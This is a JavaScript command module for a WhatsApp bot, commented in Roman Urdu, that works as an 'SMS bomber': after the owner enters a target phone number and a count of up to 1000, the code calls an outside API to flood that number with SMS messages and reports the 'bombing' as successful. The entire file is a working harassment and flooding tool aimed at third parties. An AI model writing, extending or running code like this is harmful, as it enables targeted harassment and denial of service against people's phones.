// ═══════════════════════════════════════════════════════════════════
//  AQDAS MD — SMS Bomber Command (.num) [Anti-Loop Fixed]
//  API: https://api.ramzan-ahsan.workers.dev/api/sms
// ═══════════════════════════════════════════════════════════════════

import fs from 'fs';
import path from 'path';
import { fileURLToPath } from 'url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const states = new Map();
const hookedSocks = new WeakSet();
const sentMsgIds = new Set(); // ✅ Loop rokne ke liye

function ensureHook(ctx) {
    const sock = ctx.sock;
    if (!sock || hookedSocks.has(sock)) return;
    hookedSocks.add(sock);

    sock.ev.on('messages.upsert', async ({ messages, type }) => {
        if (type !== 'notify' && type !== 'append') return;

        for (const msg of messages) {
            try {
                if (!msg?.message || !msg.key?.remoteJid) continue;
                if (sentMsgIds.has(msg.key.id)) continue; // ✅ Bot ki khud ki msg ignore karega
                if (!msg.key.fromMe) continue; // Sirf aapke (owner) messages
                
                const jid = msg.key.remoteJid;
                const state = states.get(jid);
                if (!state) continue;

                const text = msg.message.conversation || msg.message.extendedTextMessage?.text || '';
                if (!text) continue;

                // Agar nayi command hai toh skip karo (taake state kharab na ho)
                if (/^[./!#]/.test(text.trim())) continue; 

                const reply = async (t) => {
                    const sent = await sock.sendMessage(jid, { text: t }).catch(() => {});
                    if (sent?.key?.id) sentMsgIds.add(sent.key.id);
                    return sent;
                };

                // ✅ Step 2: Count Process
                if (state.step === 'await_count') {
                    // Sirf digits nikaalein (agar koi text bhi likha ho toh)
                    const cleanText = text.replace(/[^0-9]/g, ''); 
                    
                    if (!cleanText) continue; // Agar digits nahi hain toh chup chap ignore karega

                    const count = parseInt(cleanText);
                    
                    if (count <= 0 || count > 1000) {
                        await reply('⚠️ *Galat Count!* Sirf 1 se 1000 ke darmiyan number likhein (Example: 50)');
                        continue;
                    }
                    
                    states.delete(jid); // State clear karein taake loop na bane

                    // 🚀 BOOM START MESSAGE
                    const stylishStart = `╭━━━〔 🚀 *BOOM REAL STARTED* 〕━━━╮\n` +
                                         `┃ 🎯 *Target* : ${state.phone}\n` +
                                         `┃ 🔢 *Count*  : ${count}\n` +
                                         `┃ ⚡ *Status* : Hitting API...\n` +
                                         `╰━━━━━━━━━━━━━━━━━━━━━━━━╯`;
                    await reply(stylishStart);

                    // 🌐 Real Time API Call
                    try {
                        const url = `https://api.ramzan-ahsan.workers.dev/api/sms?phone=${encodeURIComponent(state.phone)}&count=${count}`;
                        const res = await fetch(url);
                        
                        if (!res.ok) throw new Error(`HTTP Error: ${res.status}`);
                        
                        const data = await res.json().catch(() => ({}));

                        // ✅ SUCCESS MESSAGE
                        const stylishSuccess = `╭━━━〔 ✅ *SUCCESS* 〕━━━╮\n` +
                                               `┃ 🎯 *Target* : ${state.phone}\n` +
                                               `┃ 🔢 *Count*  : ${count}\n` +
                                               `┃ 🟢 *Result* : ${data.message || 'Bombing Completed Successfully!'}\n` +
                                               `╰━━━━━━━━━━━━━━━━━━━╯`;
                        await reply(stylishSuccess);

                    } catch (err) {
                        await reply(`❌ *API Error:* ${err.message}\n\n_Api down hai ya number limit cross ho chuki hai._`);
                    }
                }
            } catch (e) {
                console.error('[NumBomb Hook Error]:', e.message);
            }
        }
    });
}

export default {
    name: 'num',
    alias: ['numbomb', 'smsbomb', 'bomb'],
    category: 'tools',
    async run(ctx) {
        ensureHook(ctx);
        
        const text = ctx.text || '';
        const phone = text.trim().split(' ')[0]; 

        if (!phone || phone.length < 8) {
            return ctx.reply('📝 *Usage:* .num <phone_number>\n\nExample: .num 923001234567');
        }

        states.set(ctx.jid, { phone, step: 'await_count' });

        // Step 1: Count Maange
        return ctx.reply(`🎯 *Target Set:* ${phone}\n\n🔢 *Max Count likhein* (Example: 50):`);
    }
};
